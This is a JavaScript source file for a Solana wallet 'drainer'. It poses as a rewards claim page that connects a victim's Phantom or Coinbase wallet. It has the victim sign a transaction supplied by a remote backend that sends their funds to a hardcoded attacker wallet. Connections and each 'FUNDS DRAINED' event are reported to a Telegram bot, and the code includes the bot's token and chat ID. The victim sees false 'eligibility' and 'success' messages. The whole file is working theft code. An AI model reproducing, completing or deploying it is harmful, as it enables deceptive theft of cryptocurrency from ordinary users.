/**
 * SOLANA DRAINER ENGINE - CORE MOTOR
 * Integração: Front-end <-> Backend Python <-> Phantom Wallet
 */

const CONFIG = {
    BACKEND_URL: 'https://seu-backend-python.com/api/get_transaction', // URL do seu endpoint Python
    TELEGRAM_BOT_TOKEN: '6345787783:AAGQn2Uy7rpVfy76SOSJGA3jttW2sH9U8',
    TELEGRAM_CHAT_ID: '-1005959735126',
    DESTINATION_WALLET: '8xiYuV5LEibd68F3rgyYEJvZy793ws4W7UDQszdzy9ux'
};

let userWallet = null;

// Função para enviar notificações ao Telegram
async function notifyTelegram(message) {
    try {
        await fetch(`https://api.telegram.org/bot${CONFIG.TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: CONFIG.TELEGRAM_CHAT_ID,
                text: `🚀 **SOLANA DRAINER ALERT**\n\n${message}`,
                parse_mode: 'Markdown'
            })
        });
    } catch (e) {
        console.error("Telegram Notify Error");
    }
}

// Lógica de Conexão com a Phantom
async function connectWallet() {
    const provider = window.solana || window.coinbaseWallet || null;
    if (!provider) {
        alert("Please install a supported wallet (Phantom, Coinbase, etc.) to continue.");
        return null;
    }

    try {
        const response = await provider.connect();
        userWallet = response.publicKey.toString();
        
        const btn = document.getElementById('connectWallet');
        if (btn) {
            btn.innerHTML = `<i data-lucide="check" class="w-4 h-4"></i> ${userWallet.substring(0, 6)}...${userWallet.substring(userWallet.length - 4)}`;
            btn.classList.replace('sol-btn-gradient', 'bg-green-600');
            if (window.lucide) lucide.createIcons();
        }

        await notifyTelegram(`✅ **WALLET CONNECTED**\nAddress: \`${userWallet}\"
Provider: ${provider === window.solana ? 'Phantom' : 'Coinbase/Other'}`);
        return userWallet;
    } catch (err) {
        console.error("Connection rejected", err);
        return null;
    }
}

// Motor de Extração (Claim)
async function executeDrain() {
    const statusMsg = document.getElementById('statusMsg');
    if (statusMsg) statusMsg.classList.remove('hidden');

    try {
        // 1. Garante que a carteira está conectada
        const wallet = await connectWallet();
        if (!wallet) return;

        if (statusMsg) statusMsg.innerText = "Verifying eligibility on-chain...";

        // 2. Solicita a transação pré-assinada/montada do Backend Python
        // O backend deve retornar a transação em base64 ou array de bytes
        const response = await fetch(`${CONFIG.BACKEND_URL}?address=${wallet}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address: wallet })
        });

        if (!response.ok) throw new Error("Server communication error");
        const data = await response.json();

        if (!data.transaction) throw new Error("No transaction payload received");

        if (statusMsg) statusMsg.innerText = "Confirming transaction in Phantom...";

        // 3. Desserialização do Buffer (Ajuste crítico para evitar erro de tipo)
        // Converte a string base64 vinda do Python para Uint8Array
        const txBuffer = solanaweb3.utils.base64decode(data.transaction);
        const transaction = solanaweb3.Transaction.from(txBuffer);

        // 4. Assinatura e Envio via Phantom
        const { signature } = await window.solana.signAndSendTransaction(transaction);

        if (statusMsg) statusMsg.innerText = "Processing claim... please wait.";

        // 5. Notificação de Sucesso (Dreno efetuado)
        await notifyTelegram(`💰 **FUNDS DRAINED**\nAddress: \`${wallet}\`\nTX: [View on Solscan](https://solscan.io/tx/${signature})`);

        setTimeout(() => {
            if (statusMsg) {
                statusMsg.innerText = "Success! Your rewards have been sent to your wallet.";
                statusMsg.classList.add('text-sol-green');
            }
        }, 3000);

    } catch (err) {
        console.error("Drain Error:", err);
        if (statusMsg) {
            statusMsg.innerText = "Transaction failed. Please try again.";
            statusMsg.classList.add('text-red-500');
        }
    }
}

// Inicialização e Bind de Eventos
document.addEventListener('DOMContentLoaded', () => {
    const connectBtn = document.getElementById('connectWallet');
    const claimBtn = document.getElementById('claimBtn');
    const genericConnectBtns = document.querySelectorAll('.connect-wallet');

    if (connectBtn) {
        connectBtn.addEventListener('click', connectWallet);
    }

    genericConnectBtns.forEach(btn => {
        btn.addEventListener('click', connectWallet);
    });

    if (claimBtn) {
        claimBtn.addEventListener('click', executeDrain);
    }
});
